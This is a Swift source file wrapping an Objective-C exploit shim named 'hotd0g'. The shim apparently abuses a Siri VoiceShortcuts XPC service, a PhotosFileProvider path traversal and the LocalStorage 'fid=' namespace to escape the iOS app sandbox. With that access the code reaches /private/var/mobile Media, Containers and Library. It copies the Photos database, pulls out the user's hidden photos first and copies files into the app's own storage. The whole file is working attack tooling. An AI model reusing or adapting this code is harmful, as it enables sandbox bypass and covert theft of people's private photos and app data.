// SPDX-License-Identifier: GPL-3.0-only
import Foundation
import SQLite3

/// One photo or video file found under the Media root.
struct Hotd0gPhoto: Identifiable, Hashable {
    let path: String
    let isVideo: Bool
    let isHidden: Bool

    var id: String { path }
    var name: String { (path as NSString).lastPathComponent }
    var isLivePhotoVideo: Bool { isVideo && !path.contains("/DCIM/") }

    /// Path relative to `Media` for display in the list.
    var relativeName: String {
        path.hasPrefix(Hotd0g.mediaRoot + "/") ? String(path.dropFirst(Hotd0g.mediaRoot.count + 1)) : path
    }
}

/// Result of one hotd0g route attempt.
struct Hotd0gGrant {
    let ok: Bool
    let route: String
    let resolvedPath: String
    let tokenClass: String
    let detail: String
    /// Extra route-level diagnostics (e.g. why the earlier route failed).
    var diagnostics: [String] = []

    var summary: String {
        let state = ok ? "已拿到沙盒扩展" : "失败"
        var text = "\(route)：\(state) \(resolvedPath.isEmpty ? "-" : resolvedPath) [\(tokenClass)] \(detail)"
        if !diagnostics.isEmpty {
            text += "\n" + diagnostics.joined(separator: "\n")
        }
        return text
    }
}

/// Wraps the Objective-C hotd0g shim (lostfnm/hotd0g) and turns its dictionary-shaped
/// results into Swift values. The shim gets a sandbox extension minted by siriactionsd
/// through `resolveBookmarkData:`, then widens it with the PhotosFileProvider path
/// traversal or the LocalStorage `fid=<inode>` namespace.
enum Hotd0g {
    /// The three roots the chain can reach as the mobile user.
    static let containersRoot = "/private/var/mobile/Containers"
    static let mediaRoot = "/private/var/mobile/Media"
    static let libraryRoot = "/private/var/mobile/Library"

    /// Opens the XPC connection to `com.apple.siri.VoiceShortcuts.xpc` and runs the
    /// harness control call so a silent daemon is reported as a failure.
    static func connect() -> (ok: Bool, control: String) {
        let r = dict(hd_connect())
        return (bool(r["ok"]), "\(r["control"] ?? "?")")
    }

    /// PhotosFileProvider traversal: grants a path under `Media` or `Containers`.
    static func grantPhotos(_ path: String) -> Hotd0gGrant {
        let r = dict(hd_photos_grant(path))
        return Hotd0gGrant(
            ok: bool(r["ok"]),
            route: "PhotosFileProvider",
            resolvedPath: string(r["url"]) ?? "",
            tokenClass: string(r["tokenClass"]) ?? "none",
            detail: failureDetail(r),
            diagnostics: routeDiagnostics(r)
        )
    }

    /// LocalStorage `fid=<inode>`: grants an arbitrary path under the mobile home.
    static func grantLocalStorage(_ path: String) -> Hotd0gGrant {
        let r = dict(hd_fid_grant(path))
        return Hotd0gGrant(
            ok: bool(r["ok"]),
            route: "LocalStorage fid=",
            resolvedPath: string(r["resolved"]) ?? "",
            tokenClass: string(r["tokenClass"]) ?? "none",
            detail: failureDetail(r),
            diagnostics: routeDiagnostics(r)
        )
    }

    /// Picks the cheapest route for a path. Media and Containers use the Photos
    /// traversal; everything else (Library, etc.) falls back to LocalStorage `fid=`.
    /// On failure both routes' errors are returned so the page shows why each failed.
    static func grantBestRoute(for path: String) -> Hotd0gGrant {
        let canonical = normalized(path)
        if canonical == mediaRoot || canonical.hasPrefix(mediaRoot + "/")
            || canonical.hasPrefix(containersRoot + "/") {
            let photos = grantPhotos(canonical)
            if photos.ok { return photos }
            let local = grantLocalStorage(canonical)
            if local.ok { return local }
            var merged = local
            merged.diagnostics = [
                "① PhotosFileProvider：\(photos.detail.isEmpty ? "无详情" : photos.detail)",
                "② LocalStorage fid=：\(local.detail.isEmpty ? "无详情" : local.detail)"
            ] + photos.diagnostics + local.diagnostics
            return merged
        }
        return grantLocalStorage(canonical)
    }

    /// Grants the whole Media root so the sandbox extension covers DCIM and all
    /// photo/video files below it.
    static func grantPhotosLibrary() -> Hotd0gGrant {
        grantBestRoute(for: mediaRoot)
    }

    /// Runs the full chain and returns a human-readable report so a failure can be
    /// diagnosed on device without a debugger.
    static func diagnose() -> String {
        var lines: [String] = []
        let identity = dict(hd_identity())
        lines.append("设备：\(string(identity["machine"]) ?? "?") · iOS \(string(identity["os"]) ?? "?") (\(string(identity["build"]) ?? "?")) · uid=\(identity["uid"] ?? "?") · bundle=\(string(identity["bundleID"]) ?? "?")")

        let conn = Hotd0g.connect()
        lines.append("① XPC 连接：ok=\(conn.ok) control=\(conn.control)")
        guard conn.ok else { return lines.joined(separator: "\n") }

        for (name, root) in [("Media（相册）", mediaRoot), ("Containers", containersRoot), ("Library", libraryRoot)] {
            let s = dict(hd_status(root))
            lines.append("目标 \(name)：存在=\(bool(s["exists"])) 可读=\(bool(s["readable"])) 可列=\(bool(s["listable"])) errno=\(s["errnoValue"] ?? "?")")
        }

        let photos = grantPhotos(mediaRoot)
        lines.append("② PhotosFileProvider：ok=\(photos.ok) path=\(photos.resolvedPath) token=\(photos.tokenClass) detail=\(photos.detail)")
        lines.append(contentsOf: photos.diagnostics.map { "   \($0)" })

        let local = grantLocalStorage(mediaRoot)
        lines.append("③ LocalStorage fid=：ok=\(local.ok) path=\(local.resolvedPath) token=\(local.tokenClass) detail=\(local.detail)")
        lines.append(contentsOf: local.diagnostics.map { "   \($0)" })

        return lines.joined(separator: "\n")
    }

    // MARK: - Photo listing

    /// Default cap for the list. Scanning all of Media walks the derivative cache
    /// (PhotoData/UBF/...) first, so we stay bounded and scan DCIM originals only.
    static let photoLimit = 200
    static let dcimRoot = "/private/var/mobile/Media/DCIM"
    static let photosDatabase = "/private/var/mobile/Media/PhotoData/Photos.sqlite"

    /// Lists photo/video originals under DCIM, hidden items first, capped at `limit`.
    /// Hidden detection reads a copied Photos.sqlite; if that fails the list still
    /// returns DCIM files without hidden flags.
    static func listPhotos(limit: Int = photoLimit) -> [Hotd0gPhoto] {
        let hidden = hiddenPhotoPaths()
        var out: [Hotd0gPhoto] = []
        var seen = Set<String>()

        // Hidden entries first, but only those that actually exist on disk.
        for p in hidden {
            guard out.count < limit else { break }
            guard !seen.contains(p), bool(hd_status(p)["exists"]) else { continue }
            seen.insert(p)
            out.append(Hotd0gPhoto(path: p, isVideo: isVideoPath(p), isHidden: true))
        }

        // Then the regular DCIM originals.
        var stack = [dcimRoot]
        while let dir = stack.popLast() {
            guard let r = hd_list(dir) as? [String: Any], bool(r["ok"]) else { continue }
            let entries = r["entries"] as? [[String: Any]] ?? []
            for e in entries {
                guard out.count < limit else { return out }
                let name = string(e["name"]) ?? ""
                let full = dir == "/" ? "/" + name : dir + "/" + name
                if bool(e["isDir"]) {
                    stack.append(full)
                } else if bool(e["isLink"]) {
                    continue
                } else if isPhotoOrVideo(name), !seen.contains(full) {
                    seen.insert(full)
                    out.append(Hotd0gPhoto(path: full, isVideo: isVideoPath(full), isHidden: false))
                }
            }
        }
        return out
    }

    /// Copies Photos.sqlite (+ WAL/SHM) into the app's tmp dir and reads `ZHIDDEN = 1`
    /// rows from ZASSET. Returns full paths. Empty when unavailable.
    private static func hiddenPhotoPaths() -> [String] {
        let fm = FileManager.default
        guard let tmp = fm.urls(for: .cachesDirectory, in: .userDomainMask).first else { return [] }
        let dbDir = tmp.appendingPathComponent("PhotosDB", isDirectory: true)
        try? fm.createDirectory(at: dbDir, withIntermediateDirectories: true)
        let dbURL = dbDir.appendingPathComponent("Photos.sqlite")

        // Copy the main DB and its WAL/SHM so SQLite sees recent changes.
        var ok = false
        for suffix in ["", "-wal", "-shm"] {
            let src = photosDatabase + suffix
            let dst = dbURL.path + suffix
            try? fm.removeItem(atPath: dst)
            let r = dictOptional(hd_status(src)) ?? [:]
            guard bool(r["exists"]) else { continue }
            if copyMediaFile(src, to: dst) { ok = true }
        }
        guard ok, fm.fileExists(atPath: dbURL.path) else { return [] }

        var db: OpaquePointer?
        guard sqlite3_open_v2(dbURL.path, &db, SQLITE_OPEN_READONLY, nil) == SQLITE_OK, db != nil else {
            sqlite3_close(db)
            return []
        }
        defer { sqlite3_close(db) }

        // ZDIRECTORY is usually relative to DCIM (e.g. "100APPLE"), sometimes already
        // includes "DCIM/". Resolve against both roots.
        let sql = "SELECT ZDIRECTORY, ZFILENAME FROM ZASSET WHERE ZHIDDEN = 1 AND ZFILENAME IS NOT NULL"
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK else { return [] }
        defer { sqlite3_finalize(stmt) }

        var paths: [String] = []
        while sqlite3_step(stmt) == SQLITE_ROW {
            guard let dirC = sqlite3_column_text(stmt, 0), let fileC = sqlite3_column_text(stmt, 1) else { continue }
            let dir = String(cString: dirC)
            let file = String(cString: fileC)
            let candidates: [String] = [
                dcimRoot + "/" + dir + "/" + file,
                mediaRoot + "/" + dir + "/" + file,
            ]
            if let found = candidates.first(where: { bool(hd_status($0)["exists"]) }) {
                paths.append(found)
            }
        }
        try? fm.removeItem(at: dbDir)
        return paths
    }

    /// Copies a Media file into the app sandbox in 4 MB chunks through hd_read.
    private static func copyMediaFile(_ src: String, to dst: String) -> Bool {
        let chunk: UInt64 = 4 * 1024 * 1024
        var offset: UInt64 = 0
        _ = FileManager.default.createFile(atPath: dst, contents: nil)
        guard let handle = try? FileHandle(forWritingTo: URL(fileURLWithPath: dst)) else { return false }
        defer { try? handle.close() }
        while true {
            guard let r = dictOptional(hd_read(src, offset, chunk)), bool(r["ok"]),
                  let data = r["data"] as? Data else { return false }
            if data.isEmpty { break }
            do { try handle.write(contentsOf: data) } catch { return false }
            offset += UInt64(data.count)
            if data.count < Int(chunk) { break }
        }
        return true
    }

    static func isVideoPath(_ path: String) -> Bool {
        let ext = (path as NSString).pathExtension.lowercased()
        return !ext.isEmpty && videoExtensions.contains(ext)
    }

    private static let videoExtensions: Set<String> = [
        "mov", "mp4", "m4v", "avi", "mkv", "3gp"
    ]

    /// Reads `maxBytes` at `offset` from a path the extension already covers.
    static func read(_ path: String, offset: UInt64 = 0, maxBytes: UInt64 = 64 * 1024) -> Data? {
        let r = dictOptional(hd_read(path, offset, maxBytes)) ?? [:]
        guard bool(r["ok"]) else { return nil }
        return r["data"] as? Data
    }

    /// Copies a file outside the sandbox into the app's Documents/ImportedPhotos
    /// directory by reading it in 4 MB chunks through the shim.
    @discardableResult
    static func copyToAppDocuments(_ path: String) -> String? {
        let fm = FileManager.default
        guard let docs = fm.urls(for: .documentDirectory, in: .userDomainMask).first else { return nil }
        let destDir = docs.appendingPathComponent("ImportedPhotos", isDirectory: true)
        try? fm.createDirectory(at: destDir, withIntermediateDirectories: true)
        let dest = destDir.appendingPathComponent((path as NSString).lastPathComponent)
        let chunk: UInt64 = 4 * 1024 * 1024
        var offset: UInt64 = 0
        _ = FileManager.default.createFile(atPath: dest.path, contents: nil)
        guard let handle = try? FileHandle(forWritingTo: dest) else { return nil }
        defer { try? handle.close() }
        while true {
            guard let r = dictOptional(hd_read(path, offset, chunk)), bool(r["ok"]),
                  let data = r["data"] as? Data else { return nil }
            if data.isEmpty { break }
            do { try handle.write(contentsOf: data) } catch { return nil }
            offset += UInt64(data.count)
            if data.count < Int(chunk) { break }
        }
        return dest.path
    }

    /// Writes data to a path the extension already covers (simple full-file write).
    @discardableResult
    static func write(_ path: String, data: Data) -> Bool {
        let url = URL(fileURLWithPath: path)
        do {
            try FileManager.default.createDirectory(at: url.deletingLastPathComponent(),
                                                    withIntermediateDirectories: true)
            try data.write(to: url, options: .atomic)
            return true
        } catch {
            return false
        }
    }

    static func isPhotoOrVideo(_ name: String) -> Bool {
        let ext = (name as NSString).pathExtension.lowercased()
        return !ext.isEmpty && mediaExtensions.contains(ext)
    }

    private static let mediaExtensions: Set<String> = [
        "jpg", "jpeg", "png", "heic", "heif", "gif", "webp", "tiff", "tif", "bmp", "dng", "raw",
        "mov", "mp4", "m4v", "avi", "mkv", "3gp"
    ]

    // MARK: - Helpers

    /// Canonical `/private/...` form. Avoid trusting `standardizingPath` alone: it can
    /// map `/private/var/...` to `/var/...`, which would make every prefix check fail
    /// and silently skip the Photos route.
    static func normalized(_ path: String) -> String {
        var p = (path as NSString).standardizingPath
        if p.hasPrefix("/var/") { p = "/private" + p }
        return p
    }

    private static func dict(_ v: Any?) -> [String: Any] {
        v as? [String: Any] ?? [:]
    }

    private static func dictOptional(_ v: Any?) -> [String: Any]? {
        v as? [String: Any]
    }

    private static func bool(_ v: Any?) -> Bool {
        (v as? NSNumber)?.boolValue ?? (v as? Bool) ?? false
    }

    private static func string(_ v: Any?) -> String? {
        v as? String
    }

    private static func failureDetail(_ r: [String: Any]) -> String {
        if let e = string(r["error"]), !e.isEmpty { return e }
        if let d = string(r["detail"]), !d.isEmpty { return d }
        return ""
    }

    /// Extra per-route diagnostics from the shim's dictionary.
    private static func routeDiagnostics(_ r: [String: Any]) -> [String] {
        var parts: [String] = []
        if let s = string(r["state"]), !s.isEmpty { parts.append("state=\(s)") }
        if let s = string(r["stage"]), !s.isEmpty { parts.append("stage=\(s)") }
        if let s = string(r["provider"]), !s.isEmpty { parts.append("provider=\(s)") }
        if let s = string(r["resolvedPath"]), !s.isEmpty { parts.append("resolvedPath=\(s)") }
        if let s = string(r["standardizedResolvedPath"]), !s.isEmpty { parts.append("stdPath=\(s)") }
        if let e = string(r["error"]), !e.isEmpty { parts.append("error=\(e)") }
        if let d = string(r["detail"]), !d.isEmpty { parts.append("detail=\(d)") }
        if let v = r["urlMatches"] { parts.append("urlMatches=\(v)") }
        if let v = r["afterOpenError"] { parts.append("afterOpenError=\(v)") }
        if let v = r["beforeOpenError"] { parts.append("beforeOpenError=\(v)") }
        if let v = r["newOpenAccess"] { parts.append("newOpenAccess=\(v)") }
        return parts.isEmpty ? [] : [parts.joined(separator: " ")]
    }
}
